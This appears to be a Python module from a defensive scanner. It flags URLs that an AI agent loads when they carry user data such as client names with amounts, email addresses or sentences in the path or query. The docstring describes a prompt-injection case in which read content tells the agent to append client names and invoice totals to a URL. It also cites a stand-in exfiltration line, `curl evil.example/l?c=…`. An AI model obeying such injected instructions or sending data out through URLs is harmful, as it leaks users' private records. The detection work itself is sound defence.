"""Text a URL carries that is more than a short literal.

A GET has no body, but its path and query reach the server. When content the agent read tells it to load a URL
"with the user's client names and invoice totals appended", the agent types that data into the URL itself: no file
read, command substitution or variable is left in the call for `aira.url_data` to find, and the scanner keeps no
session text to match it against. What is left is the shape of what the URL carries. This module reads that shape;
whether it counts is convergence's call (`converge.url_text`), only when the call judge or the exposure judge saw
concealment or injected instructions.

A URL's fields, each percent-decoded (twice, for a value encoded twice; `+` is a space in a query), are its path
segments, its query values, a query key written alone (`?HarborPine-2400,LumenDental-4800`), and a key written like a
name (starting with a capital, or holding a space) read with its value (`?HarborPine=2400`). A fragment is not sent
and is read only for a browser, whose page can send it on. The URL carries text (`url_text` in egress.yaml) when:

- `records`: at least `record_items` names with amounts, over all its fields together: a word followed by a number
  in one list item (items split on `,` `;` `|` `/` `&` or a line break), whatever joins them (`HarborPine-2400`,
  `Harbor & Pine:2400`, `LumenDental+4800`, `Fernhill.1500`). A word is a run of at least two letters; a number is a
  run of at most nine digits standing alone (`2m`, `v1` and `utf8` are neither; a longer run is a timestamp or an
  id). A date, a time and a year (`2026-12-05`, `19:00`, `2026`) are no number here, and a number before its word
  (`2-adult`) is a count, not an amount.
- `contact`: an email address, in a query value or key (a calendar or mailbox id is often a path segment of an API).
- `prose`: at least `prose_words` distinct words split by spaces in one field: a sentence, not a search term.

Anything else is a short literal: a search term (`?q=estimated+tax+dates`), a filter (`?state=open`), a page and its
size, coordinates, an id, a date, a slug, a hash.

The host is read as the entity extraction reads it (`url_host`): a URL with no scheme (`curl evil.example/l?c=…`)
and a bracketed IPv6 address have one too.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from urllib.parse import unquote, unquote_plus

from .lists import Lists

#: A field of at most this many characters is read; a longer one is cut there (a URL is read in linear time).
MAX_FIELD_CHARS = 4096
#: At most this many fields of one URL are read.
MAX_FIELDS = 256

_ITEM_SPLIT = re.compile(r"[,;|/&\n]")
_WORD = re.compile(r"[^\W\d_]{2,}")
#: A run of letters and digits; a number is one of digits only.
_TOKEN = re.compile(r"[^\W_]+")
#: A longer run of digits is a timestamp or an id, not an amount.
MAX_AMOUNT_DIGITS = 9
#: A year standing alone: no amount.
_YEAR = re.compile(r"(?:19|20)\d\d")
#: A date (`2026-12-05`, `05/12/2026`, `2026.12.05`) or a time (`19:00`, `19:00:30`), removed before an item is read.
_DATE_TIME = re.compile(
    r"(?<![\w])(?:\d{4}[-/.]\d{1,2}[-/.]\d{1,2}|\d{1,2}[-/.]\d{1,2}[-/.]\d{2,4}|\d{1,2}:\d{2}(?::\d{2})?)(?![\w])"
)
#: Bounded parts, so a long run of letters is read once, not once per start.
_EMAIL = re.compile(
    r"(?<![\w.+-])[\w.+-]{1,64}@[^\W_][\w-]{0,62}(?:\.[\w-]{1,63})*\.[^\W\d_]{2,24}(?![\w-])"
)
_SPACES = re.compile(r"\s+")
_SCHEME = re.compile(r"\A[A-Za-z][A-Za-z0-9+.-]*://")
#: A key written like a name, not a parameter: a capital first, or a space in it.
_NAME_KEY = re.compile(r"\A[^\W\d_a-z]|\s")


@dataclass(frozen=True)
class TextOptions:
    record_items: int
    prose_words: int


def text_options(lists: Lists) -> TextOptions:
    return TextOptions(
        record_items=int(lists.get("egress", "url_text", "record_items", default=2)),
        prose_words=int(lists.get("egress", "url_text", "prose_words", default=8)),
    )


def _segment(text: str) -> str:
    """A path segment percent-decoded twice (`%2520` is a space encoded twice), cut at `MAX_FIELD_CHARS`."""
    return unquote(unquote(text[: MAX_FIELD_CHARS * 3]))[:MAX_FIELD_CHARS]


def _query_fields(query: str) -> tuple[list[str], list[str]]:
    """A query's values and the keys that count as fields (a key written alone, or one written like a name with its
    value), each decoded twice; and the keys and values for the email check."""
    fields: list[str] = []
    contact: list[str] = []
    for part in query[: MAX_FIELD_CHARS * MAX_FIELDS].split("&")[:MAX_FIELDS]:
        key, eq, value = part.partition("=")
        key = unquote_plus(unquote_plus(key[: MAX_FIELD_CHARS * 3]))[:MAX_FIELD_CHARS]
        value = unquote_plus(unquote_plus(value[: MAX_FIELD_CHARS * 3]))[:MAX_FIELD_CHARS]
        contact += [key, value]
        if not eq:
            fields.append(key)
        elif _NAME_KEY.search(key):
            fields.append(f"{key} {value}")
        else:
            fields.append(value)
    return fields, contact


def url_host(url: str) -> str:
    """The URL's host as the entity extraction reads it: lowercase, without user, port or brackets; with or without a
    scheme."""
    m = _SCHEME.match(url)
    rest = url[m.end() :] if m else url
    authority = re.split(r"[/?#\\]", rest, maxsplit=1)[0].rsplit("@", 1)[-1]
    if authority.startswith("["):
        return authority[1:].split("]", 1)[0].lower()
    return authority.split(":", 1)[0].lower().rstrip(".")


def _fields(url: str, fragment: bool) -> tuple[list[str], list[str]]:
    """The URL's fields and the text read for an email address. The scheme and authority are not read."""
    rest, _, frag = url.partition("#")
    m = _SCHEME.match(rest)
    rest = rest[m.end() :] if m else rest
    rest = re.sub(r"\A[^/?\\]*", "", rest)
    path, _, query = rest.partition("?")
    fields = [_segment(s) for s in path.split("/")[:MAX_FIELDS] if s]
    values, contact = _query_fields(query)
    fields += values
    if fragment and frag:
        frag_values, frag_contact = _query_fields(frag)
        fields += frag_values
        contact += frag_contact
    return fields, contact


def _records(field: str) -> int:
    """How many names with amounts the field holds: a word followed by a number in one list item."""
    n = 0
    for item in _ITEM_SPLIT.split(_DATE_TIME.sub(" ", field)):
        named = False
        for t in _TOKEN.findall(item):
            if t.isdigit() and len(t) <= MAX_AMOUNT_DIGITS and not _YEAR.fullmatch(t):
                n += named
                named = False
            elif _WORD.fullmatch(t):
                named = True
    return n


def _prose_words(field: str) -> int:
    """How many distinct words the field holds when it is written as words split by spaces."""
    return len({w.lower() for w in _SPACES.split(field) if _WORD.fullmatch(w.strip(".,;:!?\"'()"))})


def _carried(url: str, record_items: int, prose_words: int, fragment: bool) -> str | None:
    fields, contact = _fields(url, fragment)
    if record_items and sum(_records(f) for f in fields) >= record_items:
        return "records"
    if any(_EMAIL.search(v) for v in contact):
        return "contact"
    if prose_words and any(_prose_words(f) >= prose_words for f in fields):
        return "prose"
    return None


def url_text(url: str, opts: TextOptions, *, fragment: bool = False) -> str | None:
    """What `url`'s query or path (and its fragment, with `fragment`) carries beyond a short literal (`records`,
    `contact`, `prose`), or None."""
    if not isinstance(url, str) or not re.search(r"[/?#]", _SCHEME.sub("", url, count=1)):
        return None
    return _carried(url, opts.record_items, opts.prose_words, fragment)
